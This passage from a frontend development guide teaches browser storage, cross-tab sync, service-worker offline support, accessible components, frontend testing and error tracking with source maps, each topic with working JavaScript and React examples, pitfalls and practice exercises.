  const key = k => `${namespace}:v${version}:${k}`;    // versioned keys: change the shape, bump the version
  return {
    get(k, fallback = null) {
      try {
        const raw = localStorage.getItem(key(k));
        return raw === null ? fallback : JSON.parse(raw);
      } catch {
        return fallback;                                // corrupted JSON or storage unavailable
      }
    },
    set(k, value) {
      try {
        localStorage.setItem(key(k), JSON.stringify(value));
        return true;
      } catch (err) {
        console.warn('Could not save', k, err.name);    // QuotaExceededError, SecurityError…
        return false;
      }
    },
    remove(k) { try { localStorage.removeItem(key(k)); } catch {} },
  };
}

const prefs = createStore('myapp');
prefs.set('theme', 'dark');
prefs.get('theme', 'light');                            // → 'dark'
```

### Build it: IndexedDB without the pain

IndexedDB's raw API is event-based and verbose. A tiny promise wrapper covers most needs (libraries such as `idb` do this well):

```js
function openDB(name, version, upgrade) {
  return new Promise((resolve, reject) => {
    const req = indexedDB.open(name, version);
    req.onupgradeneeded = () => upgrade(req.result, req.oldVersion);   // create/migrate object stores
    req.onsuccess = () => resolve(req.result);
    req.onerror = () => reject(req.error);
    req.onblocked = () => reject(new Error('Close other tabs of this app to upgrade the database'));
  });
}

function tx(db, store, mode, fn) {
  return new Promise((resolve, reject) => {
    const t = db.transaction(store, mode);
    const result = fn(t.objectStore(store));
    t.oncomplete = () => resolve(result?.result);
    t.onerror = () => reject(t.error);
    t.onabort = () => reject(t.error);
  });
}

const db = await openDB('notes-app', 1, (db) => {
  db.createObjectStore('notes', { keyPath: 'id' });
});
await tx(db, 'notes', 'readwrite', s => s.put({ id: 'n1', text: 'Buy milk', updatedAt: Date.now() }));
const note = await tx(db, 'notes', 'readonly', s => s.get('n1'));
```

Values are stored with the **structured clone algorithm**, so you can store objects, arrays, `Date`, `Map`, `Blob` and `File` directly, without `JSON.stringify`.

### Build it: cross-tab sync

Users open your app in several tabs. Log out in one, and the others should log out too. Change the theme in one, and the others should follow. Two built-in tools:

**1. The `storage` event** fires in **other** tabs of the same origin when `localStorage` changes:

```js
window.addEventListener('storage', (event) => {
  if (event.key === 'myapp:v1:theme') applyTheme(JSON.parse(event.newValue));
});
```

**2. `BroadcastChannel`** (Baseline since March 2022) sends any structured-cloneable message to every other tab, window, iframe or worker of the same origin listening on the same channel name:

```js
const channel = new BroadcastChannel('auth');

// tab A
function logout() {
  clearSession();
  channel.postMessage({ type: 'logout' });   // the sender does NOT receive its own message
}

// every tab
channel.onmessage = (event) => {
  if (event.data.type === 'logout') {
    clearSession();
    location.assign('/login');
  }
};
```

Use `BroadcastChannel` for events ("logged out", "cart updated", "new version deployed") and the `storage` event when the state itself lives in `localStorage`. To make only **one** tab do something (hold the single WebSocket connection, run a sync), use the **Web Locks API**: `navigator.locks.request('sync-leader', async () => { /* only one tab at a time runs this */ })`.

### React version

Read browser storage with `useSyncExternalStore` so every component, and every tab via the `storage` event, stays consistent:

```tsx
import { useCallback, useMemo, useSyncExternalStore } from 'react';

export function useLocalStorage<T>(key: string, fallback: T) {
  const subscribe = useCallback((onChange: () => void) => {
    const onStorage = (e: StorageEvent) => { if (e.key === key) onChange(); };   // other tabs
    window.addEventListener('storage', onStorage);
    window.addEventListener('local-storage', onChange);                          // this tab
    return () => {
      window.removeEventListener('storage', onStorage);
      window.removeEventListener('local-storage', onChange);
    };
  }, [key]);

  // getSnapshot must return a stable value: return the raw string, parse outside
  const raw = useSyncExternalStore(subscribe, () => localStorage.getItem(key), () => null);
  const value = useMemo<T>(() => {
    if (raw === null) return fallback;
    try { return JSON.parse(raw) as T; } catch { return fallback; }   // corrupted or hand-edited data must not crash the render
    // eslint-disable-next-line react-hooks/exhaustive-deps -- re-parse only when the stored text changes
  }, [raw]);

  const setValue = useCallback((next: T) => {
    localStorage.setItem(key, JSON.stringify(next));
    window.dispatchEvent(new Event('local-storage'));   // the storage event doesn't fire in the writing tab
  }, [key]);

  return [value, setValue] as const;
}
```

Returning the raw **string** from `getSnapshot` matters: strings compare by value, so React only re-renders when the stored text actually changes. Returning `JSON.parse(...)` would create a new object on every call and cause an infinite render loop. Parsing inside `useMemo` keyed on that string gives callers the same object until the stored text changes, so it is safe to use in effect dependency arrays, and the `try/catch` means bad data falls back instead of crashing the component. The third argument is the server snapshot for SSR, where `localStorage` doesn't exist. Like the plain wrapper above, a production version should also guard `setItem` (quota) and validate the parsed shape (the stored data may come from an older version of your app).

### Pitfalls

- **Storing auth tokens in `localStorage`.** Any XSS can read and exfiltrate them. Prefer `HttpOnly` cookies ([topic 42](#42-frontend-security-essentials)).
- **Large synchronous writes.** `localStorage.setItem` with a 2 MB JSON string blocks the main thread. Use IndexedDB for anything big.
- **Assuming storage persists.** Eviction, Safari's seven-day rule, users clearing data, and private browsing all delete it. Local storage is a cache, unless you've asked for persistence and handled failure.
- **No schema versioning.** Version 2 of your app reads version 1's data and crashes. Version your keys (as in the wrapper) or migrate in IndexedDB's `onupgradeneeded`.
- **Personal data on shared devices.** Cached responses and drafts stay after logout unless you clear them. Clear storage (and caches) on logout.
- **Reading storage during server rendering** (`localStorage is not defined`), or rendering different content on the server and client (a hydration mismatch). Read storage after mount, or use the server snapshot.

### When not to use it

- **The source of truth for important data.** The server is. Local storage is for speed, offline support and preferences.
- **Data that should be in the URL** (filters, the current page): put it in the URL so it can be shared ([topic 14](#14-url-as-state-deep-links-filters-and-scroll-restoration)).
- **Cookies for data the server doesn't need.** Every cookie is sent with every request to that domain, including image and script requests.

### Practice

1. Build `createStore` and test it with a full quota (fill `localStorage` in a loop until it throws) and with corrupted JSON.
2. Build a notes app that stores notes in IndexedDB with a schema migration from version 1 (text only) to version 2 (text plus tags).
3. Open your app in three tabs. Implement logout-everywhere with `BroadcastChannel`, a theme that syncs with the `storage` event, and use Web Locks so only one tab polls for notifications.

Stuck? See the [hints and solutions for this topic](#s27-browser-storage-and-cross-tab-sync).

---

## 28. Offline support: service workers and IndexedDB

### The problem

Mobile networks drop constantly: in elevators, on trains, in basements. Without offline support, your app shows the browser's "No internet" page, and any unsaved work is lost.

### How it works: the two building blocks

| Tool | What it is | Used for |
|---|---|---|
| **Service worker** | A script that sits between your page and the network, intercepting every request | Caching files and responses, serving the app offline, background sync, push notifications |
| **IndexedDB** | A database in the browser, asynchronous, able to store large structured data | Saving user data and queued changes locally |

`localStorage` is synchronous (it blocks the main thread), holds only strings, and is small (5 MiB per origin). Use it for small preferences only, and IndexedDB for real data. [Topic 27](#27-browser-storage-and-cross-tab-sync) compares every storage option, with quotas and eviction rules.

### Build it: a minimal service worker

```js
// main.js: register it
if ('serviceWorker' in navigator) {
  navigator.serviceWorker.register('/sw.js');
}
```

```js
// sw.js
const CACHE = 'app-v1';
const APP_SHELL = ['/', '/index.html', '/styles.css', '/app.js', '/offline.html'];

self.addEventListener('install', (event) => {
  event.waitUntil(caches.open(CACHE).then(cache => cache.addAll(APP_SHELL)));
});

self.addEventListener('activate', (event) => {   // delete caches from old versions
  event.waitUntil(
    caches.keys().then(keys => Promise.all(keys.filter(k => k !== CACHE).map(k => caches.delete(k))))
  );
});

self.addEventListener('fetch', (event) => {
  const { request } = event;
  if (request.method !== 'GET') return;                           // never cache writes
  if (new URL(request.url).origin !== self.location.origin) return; // leave third-party requests alone

  event.respondWith(
    fetch(request)                                                // network first...
      .then(response => {
        if (response.ok) {                                        // don't cache 404s and 500s
          const copy = response.clone();
          event.waitUntil(caches.open(CACHE).then(cache => cache.put(request, copy)));
        }
        return response;
      })
      .catch(async () => {                                        // ...fall back to the cache when offline
        const cached = await caches.match(request);
        if (cached) return cached;
        if (request.mode === 'navigate') return caches.match('/offline.html');   // pages only
        return Response.error();
      })
  );
});
```

### Caching strategies

| Strategy | How it works | Good for |
|---|---|---|
| **Cache first** | Use the cache; go to the network only if it's missing | Fingerprinted static assets, fonts |
| **Network first** | Try the network; fall back to the cache when offline | HTML, frequently changing API data |
| **Stale-while-revalidate** | Return the cached copy, update the cache in the background | Avatars, non-critical API data |
| **Network only** | Never cache | Payments, real-time data |

In practice, most teams use **Workbox** (Google's service worker library) instead of hand-writing these strategies.

### Build it: offline writes with a queue and sync

For user actions while offline: save the change to IndexedDB, update the UI, and send the queued changes when the connection returns:

```js
window.addEventListener('online', () => syncQueuedChanges());
```

Two cautions. `navigator.onLine === true` only means the device has *a* network connection, not that your server is reachable (captive portals, dead Wi-Fi), so treat a failed request as the real signal and retry with backoff ([topic 6](#6-retry-backoff-timeouts-and-rate-limits)). And the **Background Sync API** (`registration.sync.register()`), which lets a service worker send the queue even after the tab is closed, is Chromium-only; always keep the "retry when the app is next open" path.

Small wrappers such as **idb** make IndexedDB's event-based API pleasant to use with promises.

### Pitfalls

- **Stuck on an old version.** A service worker can keep serving cached old code. Version your caches, delete old ones on `activate`, and show "A new version is available, reload?" when an update is waiting.
- **Service workers only run over HTTPS** (and `localhost` during development).
- **Caching authenticated or personal API responses** where another user of the same device could see them.
- **Conflicts.** Two devices edit the same item offline. Decide how to resolve it (last write wins, merge, or ask the user) *before* you build it.

### When not to use it

- **Apps that are useless offline** (a live trading screen, video calls). A clear "You're offline" message is enough; a service worker adds update complexity for nothing.
- **A service worker as your first caching tool.** Correct HTTP caching headers ([topic 21](#21-loading-performance-resource-hints-images-and-http-caching)) solve most repeat-visit performance with far less risk.
- **Offline writes for data with complex conflicts** (collaborative documents) unless you invest in a real sync model (CRDTs, server-side merge). A half-built offline queue that loses or duplicates data is worse than none.

### Practice

1. Make a small static site work offline with the service worker above, testing with DevTools → Network → **Offline**.
2. Build a notes app that saves to IndexedDB and syncs to a fake API when back online.
3. Implement the "new version available" prompt.

Stuck? See the [hints and solutions for this topic](#s28-offline-support-service-workers-and-indexeddb).

---

## 29. Accessibility for interactive components

### The problem

A custom dropdown built from `<div>`s may look perfect, but it can be completely unusable for someone using a keyboard, a screen reader or voice control. That's millions of people, and in many countries it's also a legal requirement.

Accessibility isn't a separate topic from the patterns above. **Every component you build needs it**, and interviewers increasingly check.

### How it works: use native HTML first

Native elements come with keyboard support, focus handling and screen reader semantics **for free**:

| Instead of | Use |
|---|---|
| `<div onclick>` | `<button>` |
| A custom modal | `<dialog>` with `showModal()` |
| A custom tooltip or menu | The `popover` attribute (Baseline since January 2025) |
| A custom checkbox | `<input type="checkbox">` (style it with CSS) |
| A custom accordion | `<details>` / `<summary>` |
| Clickable `<span>` navigation | `<a href>` |

**The first rule of ARIA: don't use ARIA if a native element does the job.** ARIA only changes what assistive technology *announces*. It doesn't add any behavior, so you must still build the keyboard handling yourself.

### Keyboard support

Everything clickable must work with the keyboard:

| Key | Expected behavior |
|---|---|
| `Tab` / `Shift+Tab` | Move between interactive elements |
| `Enter` / `Space` | Activate buttons (`Enter` follows links) |
| `Escape` | Close dialogs, menus, popovers |
| Arrow keys | Move **within** a composite widget (menu, tabs, listbox, grid) |
| `Home` / `End` | First / last item in a widget |

**Never remove focus outlines** without replacing them. Use `:focus-visible` to show them for keyboard users only:

```css
button:focus-visible { outline: 3px solid #2563eb; outline-offset: 2px; }
```

### Build it: focus management in modals

When a modal opens, focus must move **into** it, `Tab` must stay **inside** it, `Escape` must close it, and focus must return to the button that opened it.

The modern solution does most of that natively:

```html
<button id="open">Delete account</button>
<dialog id="confirm" aria-labelledby="confirm-title">
  <h2 id="confirm-title">Delete your account?</h2>
  <p>This cannot be undone.</p>
  <form method="dialog">
    <button value="cancel">Cancel</button>
    <button value="confirm">Delete</button>
  </form>
</dialog>
<script>
  const dialog = document.getElementById('confirm');
  document.getElementById('open').addEventListener('click', () => dialog.showModal());
  dialog.addEventListener('close', () => console.log('chose:', dialog.returnValue));
</script>
```

`showModal()` makes the rest of the page **inert** (unclickable and unfocusable), moves focus into the dialog, closes on `Escape`, and returns focus when it closes. The `inert` attribute can also be applied to any element by hand when building custom overlays.

### Build it: roving tabindex (toolbars, tabs, menus)

A composite widget should be **one Tab stop**; arrow keys move within it. Give only the active item `tabindex="0"`, the rest `tabindex="-1"`, and move focus with arrow keys:

```js
function rovingTabindex(container, itemSelector) {
  const items = [...container.querySelectorAll(itemSelector)];
  items.forEach((item, i) => { item.tabIndex = i === 0 ? 0 : -1; });

  container.addEventListener('keydown', (e) => {
    const current = items.indexOf(document.activeElement);
    if (current === -1) return;
    let next = current;
    if (e.key === 'ArrowRight' || e.key === 'ArrowDown') next = (current + 1) % items.length;
    else if (e.key === 'ArrowLeft' || e.key === 'ArrowUp') next = (current - 1 + items.length) % items.length;
    else if (e.key === 'Home') next = 0;
    else if (e.key === 'End') next = items.length - 1;
    else return;
    e.preventDefault();
    items[current].tabIndex = -1;
    items[next].tabIndex = 0;
    items[next].focus();
  });
}
```

### The ARIA combobox (autocomplete)

The capstone in [topic 43](#43-capstone-an-accessible-fast-autocomplete) uses this pattern:

```html
<label for="city">City</label>
<input id="city" role="combobox"
       aria-autocomplete="list"
       aria-expanded="true"
       aria-controls="city-options"
       aria-activedescendant="city-opt-2">
<ul id="city-options" role="listbox">
  <li id="city-opt-0" role="option" aria-selected="false">Paris</li>
  <li id="city-opt-1" role="option" aria-selected="false">Pune</li>
  <li id="city-opt-2" role="option" aria-selected="true">Perth</li>
</ul>
```

Focus **stays in the input** while arrow keys change which option is "active". `aria-activedescendant` tells the screen reader which option to announce.

### Build it: live regions that announce changes

Screen reader users can't see that "12 results" appeared or that a toast popped up. A **live region** announces its text whenever it changes:

```html
<div role="status" class="visually-hidden" id="search-status"></div>
<script>
  // later:
  document.getElementById('search-status').textContent = '12 results available';
</script>
```

`role="status"` waits politely for the user to pause; `role="alert"` interrupts and is for urgent errors only. The live region element must **already exist in the page** before its text changes.

```css
.visually-hidden {
  position: absolute; width: 1px; height: 1px; padding: 0; margin: -1px;
  overflow: hidden; clip-path: inset(50%); white-space: nowrap; border: 0;
}
```

### How to test

1. **Unplug the mouse.** Use your app with only the keyboard. Can you reach and operate everything? Can you always see where focus is?
2. **Use a screen reader:** VoiceOver (macOS: Cmd+F5), NVDA (Windows, free), or TalkBack (Android).
3. **Automated checks:** axe DevTools or Lighthouse's accessibility audit, and axe in your test suite ([topic 30](#30-testing-frontend-patterns)). Deque's own data says automated tests found about 57% of issues in first-time audits, so roughly half of the problems still need a human with a keyboard and a screen reader.
4. **Zoom to 200%** and check that nothing breaks or overlaps.

### Pitfalls

- **`<div role="button">` without keyboard handling.** It announces "button" but doesn't respond to Enter or Space.
- **`aria-label` on everything.** Visible text labels are better for everyone, including voice-control users who say what they see.
- **Color as the only signal** (a red border for an error). Add text and an icon too.
- **Focus lost after actions.** Deleting a list item drops focus to `<body>`, so keyboard users end up back at the top of the page. Move focus to something sensible.

### When not to use it

The exception is **ARIA**, not accessibility. Don't add ARIA where native HTML already says the right thing (`role="button"` on a `<button>`, `aria-label` that repeats visible text), and don't build a custom widget at all when a native element exists. "No ARIA is better than bad ARIA": incorrect roles and states make a page *worse* for screen reader users than no ARIA.

### Practice

1. Build a modal with `<dialog>`, then build one *without* it (handle the focus trap, Escape, inert background and focus return yourself) to appreciate what the native element does.
2. Build an accessible tabs component following the WAI-ARIA Authoring Practices "Tabs" pattern.
3. Navigate your own projects with only a keyboard and fix every problem you find.

Stuck? See the [hints and solutions for this topic](#s29-accessibility-for-interactive-components).

---

## 30. Testing frontend patterns

### The problem

The patterns in this guide are full of **time** (debounce delays, retry backoff, polling intervals), **network** (responses that are slow, out of order or failing) and **browser behavior** (scrolling, focus, observers). Those are exactly the things that are hard to test by clicking around, and exactly where regressions hide: someone "simplifies" the debounce, and six weeks later a customer reports that search shows wrong results on slow connections.

A test that waits 300 real milliseconds for a debounce is slow and flaky. A test that hits a real API is slow and breaks when the API changes. You need to **control time and the network**.

### How it works

Three techniques cover almost everything in this guide:

| Technique | What it replaces | Tools |
|---|---|---|
| **Fake timers** | `setTimeout`, `setInterval`, `Date.now()` | `vi.useFakeTimers()` (Vitest), `jest.useFakeTimers()`, `node:test` mock timers |
| **Network mocking** | `fetch` / `XMLHttpRequest` | A fake `fetch` you pass in, `vi.fn()`, or **MSW** (Mock Service Worker), which intercepts requests at the network level |
| **A simulated DOM** | A real browser | **jsdom** or happy-dom in Vitest/Jest, plus **Testing Library** to interact like a user |

And one principle: **test behavior, not implementation.** Assert "after typing 'react' quickly, exactly one request was sent, for 'react'", not "the internal timer variable was reset five times". Behavior tests survive refactoring.

Know the limits of a simulated DOM: jsdom has **no layout engine**, so `getBoundingClientRect()` returns zeros, `scrollTop` doesn't change by itself, and there's no `IntersectionObserver` or `ResizeObserver`. For virtual lists, infinite scroll, drag and drop and real focus behavior, use **browser tests** (Playwright, or Vitest's browser mode) for the final check.

### Build it: testing debounce with fake timers

```js
// debounce.test.js (Vitest)
import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import { debounce } from './debounce.js';

describe('debounce', () => {
  beforeEach(() => vi.useFakeTimers());
  afterEach(() => vi.useRealTimers());

  it('calls once, with the last arguments, after the calls stop', () => {
    const fn = vi.fn();
    const search = debounce(fn, 300);

    search('r'); search('re'); search('react');
    expect(fn).not.toHaveBeenCalled();          // nothing yet

    vi.advanceTimersByTime(299);
    expect(fn).not.toHaveBeenCalled();          // still inside the window

    vi.advanceTimersByTime(1);
    expect(fn).toHaveBeenCalledTimes(1);
    expect(fn).toHaveBeenCalledWith('react');
  });

  it('leading + trailing fires only once for a single call', () => {
    const fn = vi.fn();
    const d = debounce(fn, 100, { leading: true, trailing: true });
    d('x');
    vi.advanceTimersByTime(100);
    expect(fn).toHaveBeenCalledTimes(1);
  });

  it('cancel() drops the pending call and flush() runs it now', () => {
    const fn = vi.fn();
    const d = debounce(fn, 100);
    d('a'); d.cancel();
    vi.advanceTimersByTime(100);
    expect(fn).not.toHaveBeenCalled();

    d('b'); d.flush();
    expect(fn).toHaveBeenCalledWith('b');
  });
});
```

`vi.advanceTimersByTime(ms)` runs every timer due within that time, instantly. The whole suite runs in milliseconds and never flakes.

### Build it: testing race conditions with controllable promises

To test "a slow old response must not overwrite a fast new one", you need responses that resolve **when you say so**. `Promise.withResolvers()` (ES2024) makes that easy:

```js
import { it, expect } from 'vitest';
import { createSearch } from './search.js';   // uses AbortController internally, takes fetchFn as a parameter

it('ignores a slow response that arrives after a newer one', async () => {
  const pending = new Map();                   // query → resolvers
  const fakeFetch = (url, { signal }) => {
    const { promise, resolve, reject } = Promise.withResolvers();
    signal.addEventListener('abort', () => reject(new DOMException('Aborted', 'AbortError')));
    pending.set(new URL(url, 'http://x').searchParams.get('q'), resolve);
    return promise;
  };
  const rendered = [];
  const search = createSearch({ fetchFn: fakeFetch, render: r => rendered.push(r) });

  const first = search('re');
  const second = search('react');
  pending.get('react')({ ok: true, json: async () => ['React'] });   // the newer one answers first
  pending.get('re')({ ok: true, json: async () => ['Redux'] });      // then the stale one
  await Promise.allSettled([first, second]);

  expect(rendered).toEqual([['React']]);       // the stale result never rendered
});
```

Designing `createSearch` to take `fetchFn` as a parameter (**dependency injection**) is what makes it testable. That's a lesson that goes far beyond testing: code that receives its dependencies is easier to test, reuse and reason about.

### Build it: testing retry with backoff

```js
import { it, expect, vi } from 'vitest';
import { retry } from './retry.js';

it('retries transient failures with growing delays, then succeeds', async () => {
  vi.useFakeTimers();
  vi.spyOn(Math, 'random').mockReturnValue(1);        // remove jitter: delays become 300, 600, …
  const fn = vi.fn()
    .mockRejectedValueOnce(new TypeError('network'))
    .mockRejectedValueOnce(new TypeError('network'))
    .mockResolvedValueOnce('ok');

  const result = retry(fn, { retries: 3, baseDelay: 300 });
  await vi.advanceTimersByTimeAsync(300);              // first backoff
  await vi.advanceTimersByTimeAsync(600);              // second backoff
  await expect(result).resolves.toBe('ok');
  expect(fn).toHaveBeenCalledTimes(3);

  vi.restoreAllMocks();
  vi.useRealTimers();
});
```

Use the **async** timer helpers (`advanceTimersByTimeAsync`) when timers and promises interleave, as they do in retry: the async version lets pending promise callbacks run between timers.

### Build it: network mocking with MSW

For component and integration tests, **MSW** intercepts requests made by real `fetch` calls, so your code runs unchanged:

```js
// test/server.js
import { setupServer } from 'msw/node';
import { http, HttpResponse, delay } from 'msw';

export const server = setupServer(
  http.get('/api/search', async ({ request }) => {
    const q = new URL(request.url).searchParams.get('q');
    await delay(q === 're' ? 500 : 50);                  // make the race reproducible
    return HttpResponse.json([`${q} result`]);
  }),
);

// In a specific test, override a handler to simulate failure:
// server.use(http.get('/api/search', () => new HttpResponse(null, { status: 503 })));
```

In Node, `fetch` needs absolute URLs, so in tests either request `http://localhost/api/search` or match any origin with a pattern such as `'*/api/search'`. Start it in your test setup (`server.listen()` before all tests, `server.resetHandlers()` after each, `server.close()` at the end). The same handlers can run in the browser during development, which is great for building loading and error states before the backend exists.

### React version: Testing Library, user events and accessibility checks

```tsx
// SearchBox.test.tsx (Vitest + jsdom + @testing-library/react + @testing-library/user-event)
import { act, render, screen } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { it, expect, vi } from 'vitest';
import { SearchBox } from './SearchBox';

it('debounces input and shows results for the final query only', async () => {
  vi.useFakeTimers({ shouldAdvanceTime: true });
  const user = userEvent.setup({ advanceTimers: vi.advanceTimersByTime });
  const fetchResults = vi.fn(async (q: string) => [`${q} docs`]);

  render(<SearchBox fetchResults={fetchResults} />);
  await user.type(screen.getByRole('combobox', { name: /search/i }), 'react');
  await act(() => vi.advanceTimersByTimeAsync(300));   // act(): let React flush the state update and effect

  expect(fetchResults).toHaveBeenCalledTimes(1);
  expect(fetchResults).toHaveBeenCalledWith('react');
  expect(await screen.findByRole('option', { name: 'react docs' })).toBeTruthy();
  vi.useRealTimers();
});
```

Two details make this test reliable. `userEvent.setup({ advanceTimers })` lets user-event's own small delays run on the fake clock, and wrapping the timer advance in `act()` tells React to finish the resulting state update and effects before the assertions run.

Notice the queries: `getByRole('combobox', { name: /search/i })`. Testing Library pushes you to find elements **the way assistive technology does**, by role and accessible name. If your test can't find the input by role, a screen reader user can't either. Tests become a free accessibility check. Add **`axe-core`** (for example through `vitest-axe` or `jest-axe`) to fail tests on detectable accessibility violations. More in [06-react-guide.md §3.15](./06-react-guide.md#315-testing-vitest--react-testing-library).

### Build it: browser tests for what jsdom can't do

Virtual scrolling depends on real layout, so test it in a real browser with Playwright:

```js
// virtual-list.spec.js (Playwright Test)
import { test, expect } from '@playwright/test';

test('renders only visible rows and updates them on scroll', async ({ page }) => {
  await page.goto('/virtual-list.html');
  const list = page.locator('#list');

  const initialRows = await list.locator('[data-row]').count();
  expect(initialRows).toBeLessThan(50);                     // 100,000 items, only a window rendered

  await list.evaluate(el => { el.scrollTop = 40 * 5000; }); // jump to row 5000
  await expect(list.getByText('Row 5001', { exact: true })).toBeVisible();
  expect(await list.locator('[data-row]').count()).toBeLessThan(50);
});
```

### Pitfalls

- **Real timers in unit tests.** `await sleep(350)` makes suites slow and flaky. Use fake timers.
- **Forgetting to restore timers and mocks.** One test's fake timers leak into the next. Restore in `afterEach`.
- **Mixing fake timers with promises** using the synchronous helpers. If a test hangs or a callback never runs, switch to the async variants.
- **Testing implementation details:** internal state, private methods, the number of renders. These tests break on every refactor and catch few real bugs.
- **Mocking everything.** A test where `fetch`, the store, the router and the component's children are all mocked tests only the mocks. Mock at the boundary (the network), keep the rest real.
- **Trusting jsdom for layout.** Anything involving sizes, scrolling, observers or real focus needs a browser test.
- **Snapshot tests as the main strategy.** Huge snapshots get approved without being read. Prefer explicit assertions about behavior.

### When not to use it

- **Fake timers in end-to-end tests.** E2E tests check the real system; use real time and generous timeouts.
- **A unit test for every trivial line.** Spend testing effort where bugs are likely and costly: async flows, edge cases, state machines, money.
- **Mocking the module under test**, or asserting on log output. If you need that, the design probably needs dependency injection.

### Practice

1. Write the debounce and throttle test suites with fake timers, including `leading`, `trailing`, `cancel` and `flush`. Break the implementation on purpose and check that a test fails.
2. Refactor your search code to accept a `fetchFn`, then write the out-of-order response test with `Promise.withResolvers`.
3. Write one Playwright test for the virtual list and one Testing Library test (queries by role only) for your accessible modal, with an axe check.

Stuck? See the [hints and solutions for this topic](#s30-testing-frontend-patterns).

---

## 31. Observability: error tracking, RUM and source maps

### The problem

Your app works on your machine, in your browser, on your fast network. In production it runs on thousands of devices you've never seen, with browser extensions, flaky networks, old browser versions and data shapes you didn't expect. Without **observability**, you learn about problems from angry users, days later, with a bug report that says "it doesn't work".

The frontend is especially blind: errors happen in users' browsers, not on your servers, so nothing is logged unless your code sends it.

### How it works

Frontend observability has three pillars:

| Pillar | Answers | Examples |
|---|---|---|
| **Error tracking** | "What broke, for whom, how often, and where in the code?" | Sentry, Bugsnag, Rollbar, Datadog, or your own endpoint |
| **Real User Monitoring (RUM)** | "How fast is it for real users?" | Core Web Vitals per page ([topic 20](#20-core-web-vitals-measuring-what-users-feel)), custom timings, long animation frames |
| **Product and behavior signals** | "Did users succeed?" | Funnel drop-offs, rage clicks, zero-result searches, retries |

Two supporting pieces make the data useful:
- **Source maps** translate minified stack traces (`a.js:1:48213`) back to your original files and lines (`SearchBox.tsx:42`).
- **Context**: release version, browser, route, user ID (pseudonymous), feature flags and the user actions leading up to the error ("breadcrumbs").

### Build it: a minimal error reporter

Error-tracking services do much more, but building a small one shows what they capture and why:

```js
const RELEASE = import.meta.env?.VITE_RELEASE ?? 'dev';
const queue = [];
const seen = new Map();                         // fingerprint → count, for deduplication
const breadcrumbs = [];

function addBreadcrumb(message) {
  breadcrumbs.push({ message, at: Date.now() });
  if (breadcrumbs.length > 20) breadcrumbs.shift();   // keep the last 20 actions
}

export function report(error, extra = {}) {
  const err = error instanceof Error ? error : new Error(String(error));
  const fingerprint = `${err.name}:${err.message}:${err.stack?.split('\n')[1] ?? ''}`;
  const count = (seen.get(fingerprint) ?? 0) + 1;
  seen.set(fingerprint, count);
  if (count > 5) return;                        // don't flood the server with one error in a loop

  queue.push({
    name: err.name,
    message: err.message,
    stack: err.stack,                           // minified; the server applies source maps
    cause: err.cause ? String(err.cause) : undefined,
    url: location.pathname,                     // the path, not the full URL: query strings can hold personal data
    release: RELEASE,
    userAgent: navigator.userAgent,
    breadcrumbs: [...breadcrumbs],
    extra,
    at: Date.now(),
  });
}

function flush() {
  if (!queue.length) return;
  const body = JSON.stringify(queue.splice(0));
  navigator.sendBeacon('/errors', body);        // survives page unload
}

window.addEventListener('error', (e) => report(e.error ?? e.message));
window.addEventListener('unhandledrejection', (e) => report(e.reason));
document.addEventListener('visibilitychange', () => { if (document.visibilityState === 'hidden') flush(); });
setInterval(flush, 10_000);

// Breadcrumbs: record what the user did before the error
document.addEventListener('click', (e) => {
  const target = e.target.closest?.('button, a, [role="button"]');
  if (target) addBreadcrumb(`click: ${target.getAttribute('aria-label') ?? target.textContent?.trim().slice(0, 40)}`);
}, { capture: true });
```

Why each piece exists:
- **Fingerprinting and a cap**: one bug in a `requestAnimationFrame` loop can produce thousands of identical errors per minute per user.
- **`release`**: lets you see "this error started with version 4.12" and confirm a fix worked.
- **`sendBeacon` on `visibilitychange`**: the most reliable moment to send data before a tab is closed or a phone switches apps (`unload` and `beforeunload` are unreliable on mobile).
- **Breadcrumbs**: a stack trace says *where*; breadcrumbs say *how the user got there*.

### Build it: source maps without leaking source

Your build tool generates `.map` files that map minified code back to the original. The question is who can see them:

```js
// vite.config.js
import { defineConfig } from 'vite';
export default defineConfig({
  build: { sourcemap: 'hidden' },   // generate .map files but don't reference them from the JS
});
```

- `sourcemap: true` adds a `//# sourceMappingURL=` comment, so anyone with DevTools can read your original source.
- `'hidden'` generates the maps without the comment. **Upload them to your error tracker in CI** (with the release version), then don't deploy them publicly. Your stack traces get de-minified; your source stays private.

Either way, never put secrets in frontend code; minification is not protection ([topic 42](#42-frontend-security-essentials)).

### Build it: custom RUM timings

Core Web Vitals measure page-level experience. For an app, you also want **task timings**: how long until search results appear, how long a save takes.

```js
function measureTask(name, promise) {
  const start = performance.now();
  return promise.finally(() => {
    const duration = performance.now() - start;
    performance.measure(name, { start, duration });   // also visible in the DevTools Performance panel
    sendMetric({ name, duration: Math.round(duration), route: location.pathname });
  });
}

const results = await measureTask('search-results', fetchJson(`/api/search?q=${q}`));
```

Report **percentiles** (p75, p95), not averages: an average hides the 5% of users who wait ten seconds. Segment by device class, country and connection, because "fast on average" often means "fast in the office, slow for most customers".

### React version

- Use an **error boundary** around each route and independent widget ([topic 9](#9-loading-empty-and-error-states)), and report from `componentDidCatch`. React 19's `createRoot` also accepts `onCaughtError`, `onUncaughtError` and `onRecoverableError` options, a single place to forward React errors to your tracker:

```tsx
import { createRoot } from 'react-dom/client';
declare function report(error: unknown, extra?: Record<string, unknown>): void;
declare const App: () => React.JSX.Element;

createRoot(document.getElementById('root')!, {
  onUncaughtError: (error, info) => report(error, { componentStack: info.componentStack }),
  onCaughtError: (error, info) => report(error, { componentStack: info.componentStack, caught: true }),
  onRecoverableError: (error) => report(error, { recoverable: true }),   // e.g. hydration mismatches
}).render(<App />);
```

- React's **Profiler** component and the React DevTools profiler help you find slow renders locally; Performance Tracks (React 19.2+) show React's work directly in the Chrome Performance panel ([06-react-guide.md §4.11](./06-react-guide.md#411-newest-additions-react-191-192-and-193)).

### Pitfalls

- **Sending personal data.** Error payloads, URLs, breadcrumbs and session replays can contain emails, names, tokens and form input. Scrub them on the client *and* the server, and follow your privacy obligations (consent, data retention).
- **Noise.** Browser extensions, bots and ad blockers throw errors in your page. Filter by your own script URLs, ignore known-harmless messages (the `ResizeObserver loop` warning, [topic 17](#17-observers-intersection-resize-and-mutation)), and group by fingerprint. A dashboard with 10,000 errors gets ignored.
- **"Script error." with no details.** Errors from cross-origin scripts are hidden unless the script is loaded with `crossorigin="anonymous"` and served with CORS headers.
- **Public source maps** expose your source. Use hidden maps uploaded to your error tracker.
- **Measuring only averages and only lab data.** Use field percentiles.
- **Alerting on everything.** Alert on changes (a new error type after a release, an error rate spike), not on absolute counts.

### When not to use it

